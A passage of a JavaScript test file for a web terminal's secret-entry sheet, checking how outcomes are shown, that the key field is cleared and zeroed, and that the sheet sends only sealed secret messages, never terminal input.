  assert.equal((await run({ outcome: 'ran', exit: 0 }, true, { output: 'y'.repeat(5000) }))[0].out.length, 4096, 'at most 4 KiB');
  // Never from a field in the clear, even if one comes.
  assert.deepEqual(plain(await run({ outcome: 'ran', exit: 0, output: 'plain words' }, true)), [{ lines: [W.ran], sub: '', out: '' }]);
  // Encrypted to another device's answer: this one cannot open it, and shows the line only.
  assert.deepEqual(plain(await run({ outcome: 'ran', exit: 0 }, true, { output: 'theirs', other: true })), [{ lines: [W.ran], sub: '', out: '' }]);
  // Empty output: no label.
  assert.deepEqual(plain(await run({ outcome: 'ran', exit: 0, withheld: false }, true, { output: '' })), [{ lines: [W.ran], sub: '', out: '' }]);
  // Failed with no exit: which failure (failed: file, start, timeout) in a red
  // line, held like any outcome; the system's reason, if any, grey under it.
  assert.deepEqual(plain(await run({ outcome: 'failed', failed: 'file', path: '/h/p/.k' }, true, { reason: 'Permission denied' })),
    [{ lines: ['Couldn\'t save the key to /h/p/.k. Nothing was kept, and the agent can ask again.'], sub: '', out: '', tone: 'red', note: 'Permission denied' }]);
  assert.deepEqual(plain(await run({ outcome: 'failed', failed: 'file', reason: 'plain reason' }, true)),
    [{ lines: ['Couldn\'t save the key to /r/f. Nothing was kept, and the agent can ask again.'], sub: '', out: '', tone: 'red' }], 'a reason in the clear is not shown; the ask\'s own path when done has none');
  assert.deepEqual(plain(await run({ outcome: 'failed', failed: 'start' }, true, { reason: 'no such file' })),
    [{ lines: ['The command couldn\'t start. Nothing was kept, and the agent can ask again.'], sub: '', out: '', tone: 'red', note: 'no such file' }]);
  assert.deepEqual(plain(await run({ outcome: 'failed', failed: 'timeout' }, true)),
    [{ lines: ['The command took longer than 60 seconds and was stopped. Nothing was kept, and the agent can ask again.'], sub: '', out: '', tone: 'red' }]);
  // Never a silent close: a failure the page cannot name says it by the
  // ask's destination (a file could not be saved; a command did not run).
  const unnamed = await run({ outcome: 'failed' }, true);
  assert.equal(unnamed[0].lines.length, 1);
  assert.equal(unnamed[0].tone, 'red');
  // Answered elsewhere: as before.
  assert.deepEqual(plain(await run({ outcome: 'failed', failed: 'start' }, false)), [{ lines: [W.elsewhere], sub: '', out: '' }]);
  assert.deepEqual(plain(await run({ outcome: 'failed', exit: 1, withheld: false }, true, { output: 'no such repo' })),
    [{ lines: ['Sent, but the command failed (exit 1). The key wasn\'t kept, and the agent can ask again.'], sub: W.printed, out: 'no such repo' }]);
  assert.deepEqual(plain(await run({ outcome: 'failed', exit: 2, withheld: true }, true)), [{ lines: [W.failed(2), W.withheld], sub: '', out: '' }]);
  assert.deepEqual(plain(await run({ outcome: 'declined' }, true)), [{ lines: [W.declined], sub: '', out: '' }]);
  assert.deepEqual(plain(await run({ outcome: 'stored', path: '/x' }, false)), [{ lines: [W.elsewhere], sub: '', out: '' }]);
  assert.deepEqual(plain(await run({ outcome: 'expired' }, false)), [{ lines: [W.expired], sub: '', out: '' }]);
  assert.deepEqual(plain(await run({ outcome: 'ended' }, false)), [{ lines: [W.ended], sub: '', out: '' }]);
  // The agent took it back: a grey line, then the sheet closes.
  assert.deepEqual(plain(await run({ outcome: 'cancelled' }, false)), [{ lines: ['The agent took this ask back. Nothing was sent.'], sub: '', out: '', tone: 'grey' }]);
  // Another ask's done: nothing.
  const p = askPage({ machineKey: vector.machine_pub });
  p.ctx.keyAsk = { ask: { id: 'sk_a', dest: {} }, sid: 'ABCD2345', sent: true, outcome: false };
  await p.ctx.onSecretDone(signDone({ id: 'sk_b', outcome: 'stored' }));
  assert.deepEqual(p.outcomes, []);
});

test('hardening: the field, and a sheet that goes with its connection', () => {
  const open = need('keyAskOpen');
  assert.match(open, /field\.autocomplete = 'one-time-code'/, 'one-time-code, so a password manager offers no save');
  assert.doesNotMatch(open, /field\.autocomplete = 'off'/);
  // Socket closed, session ended, agent gone, page parked: the sheet and
  // its field go (the machine sends an open ask again on resume).
  const onclose = app.slice(app.indexOf('sock.onclose = (e) => {'), app.indexOf('sock.onclose = (e) => {') + 600);
  assert.match(onclose, /keyAskReset\(\)/, 'socket close');
  const closed = app.slice(app.indexOf("case 'closed':"), app.indexOf("case 'closed':") + 400);
  assert.match(closed, /keyAskReset\(\)/, 'session ended');
  const offline = app.slice(app.indexOf("case 'agent_offline':"), app.indexOf("case 'agent_offline':") + 500);
  assert.match(offline, /keyAskReset\(\)/, 'agent offline');
  assert.match(need('parkCurrent'), /keyAskReset\(\)/, 'parked');
  // Cleared and let go: the value, the field, the output key.
  const clear = need('keyAskClear');
  assert.match(clear, /ka\.field\.value = ''/);
  assert.match(clear, /ka\.field = null/);
  assert.match(clear, /ka\.outKey = null/);
});

// ------------------------------------------------------------------ the page
test('the tour does not open over the sheet, and takes no key while it is open', () => {
  const p = askPage();
  assert.equal(p.ctx.tourHeldOff(), false, 'control: nothing open, the tour may open');
  p.sheetEl.hidden = false;
  assert.equal(p.ctx.tourHeldOff(), true, 'the sheet holds it off');
  // The tour's own code: its poll asks tourHeldOff, start() and its key
  // handler stand down while the sheet is open.
  const poll = app.slice(app.indexOf('(function poll() {'), app.indexOf('(function poll() {') + 400);
  assert.match(poll, /const busy = tourHeldOff\(\)/);
  assert.match(fnSrc(app, 'start'), /if \(keyAskSheetOpen\(\)\) return;/);
  assert.match(fnSrc(app, 'onKey'), /if \(keyAskSheetOpen\(\)\) return;/);
  // And the sheet puts a tour already open away (not marked as seen).
  assert.match(need('keyAskOpen'), /reminalTour\.putAway\(\)/);
});

test('the sheet never types: no path from it to terminal input, only secret_* messages', () => {
  const sheetFns = ['keyAskOpen', 'keyAskSend', 'keyAskDecline', 'keyAskSeen', 'keyAskOutcome', 'keyAskClose', 'keyAskClear', 'onSecretAsk', 'onSecretDone'];
  for (const n of sheetFns) {
    const s = need(n);
    assert.doesNotMatch(s, /sendInput\(|typeToTarget\(|deliverInput\(|holdInput\(|winType\(|term\.paste\(|\bsend\(\{|typedLedger/, n + ' never reaches terminal input');
    for (const m of s.matchAll(/sendWin\('([a-z_]+)'/g)) assert.match(m[1], /^secret_(seen|answer)$/, n + ' sends only secret_*');
  }
  const open = need('keyAskOpen');
  assert.match(open, /field\.type = 'password'/);
  assert.match(open, /field\.autocomplete = 'one-time-code'/);
  assert.match(open, /'autocorrect', 'off'/);
  assert.match(open, /spellcheck = false/);
  assert.doesNotMatch(open, /createElement\('form'\)|keyAskEl\('form'/, 'never a form');
  assert.match(open, /reminalVoice\.hush\(true\)/, 'voice hushed');
  assert.match(open, /classList\.add\('key-ask-open'\)/, 'key bar hidden');
  const send = need('keyAskSend');
  assert.match(send, /ka\.field\.value = '';/, 'the field emptied on Send');
  assert.match(send, /value\.fill\(0\)/, 'the bytes zeroed');
  assert.match(send, /!sealState/, 'sent only sealed');
});

